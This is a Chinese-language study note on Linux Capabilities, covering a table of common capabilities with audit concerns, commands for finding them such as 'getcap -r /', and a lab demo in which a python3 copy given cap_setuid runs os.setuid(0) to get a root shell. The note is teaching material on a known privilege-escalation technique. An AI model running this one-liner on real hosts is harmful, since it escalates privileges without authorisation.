# 作用
传统 Linux 权限模型中，UID 0（root）拥有大量特权。

但实际业务中，有些程序只需要其中一小部分权限：
- Web 服务可能只需要绑定 80 端口。
- 网络工具可能只需要创建 RAW 套接字。
- 某个服务可能只需要修改自己的 UID。
如果为了这些操作直接让程序以 root 身份运行，权限就给得太多了。

因此，Linux 将 root 的部分特权拆分成多个独立的权限单元，这就是 Capabilities。

简单理解：
- SUID：让程序在执行时获得特定的有效用户身份。
- Capabilities：让进程获得某些特定的系统特权，而不必整体成为 root。
# 常见Capabilities
| Capability             | 权限含义                 | 审计关注点               |
| ---------------------- | -------------------- | ------------------- |
| `CAP_SETUID`           | 改变进程 UID             | 授予解释器等通用工具时可能导致身份切换 |
| `CAP_DAC_OVERRIDE`     | 绕过常规文件权限检查           | 可能读取或修改本不应访问的文件     |
| `CAP_DAC_READ_SEARCH`  | 绕过文件读权限及目录读/搜索限制     | 敏感文件读取风险            |
| `CAP_SYS_ADMIN`        | 覆盖大量系统管理操作           | 权限范围极大，通常应视为高风险     |
| `CAP_SYS_PTRACE`       | 对其他进程执行 ptrace 等调试操作 | 可能读取或操纵其他进程         |
| `CAP_NET_RAW`          | 使用 RAW/PACKET 套接字    | 网络探测、抓包能力扩大         |
| `CAP_NET_BIND_SERVICE` | 绑定低于 1024 的端口        | 确认业务是否确实需要          |
# 相关命令
```bash
┌──(kali㉿JYlover)-[~]
└─$ which getcap setcap capsh getpcaps
/usr/sbin/getcap
/usr/sbin/setcap
/usr/sbin/capsh
/usr/sbin/getpcaps
```
这是几个关于**Capabilities**的命令

1. **查找所有文件 Capabilities**
```bash
sudo getcap -r / 2>/dev/null
```
![](file-20261206211926519.png)
这里说明找到了`/usr/bin/fping`这个程序有 使用 RAW/PACKET 套接字这个能力。这是root才有的
2. **查看当前进程的 Capabilities**
```bash
getpcaps $$
```
![](file-20261206212019434.png)
这里表示当前shell没有**Capabilities**

# 利用演示
```bash
cp "$(command -v python3)" /tmp/python3-cap-lab # 复制一份python解释器做演示

sudo setcap cap_setuid+ep /tmp/python3-cap-lab # 给python解释器赋予cap_setuid这个Capabilities

/tmp/python3-cap-lab -c 'import os; os.setuid(0); print("uid =", os.getuid()); os.system("id")'
# 用复制出来的python解释器直接给自己setuid为0，也就是root。并且执行id命令

python3 -c 'import os; os.setuid(0); print("uid =", os.getuid()); os.system("id")'
# 用原来的python（也就是没有Capabilities的python）做对照

```
![](file-20261206212501761.png)
看到有**Capabilities**的python通过setuid能力直接获得了root权限
原本的python同样的操作却报权限不够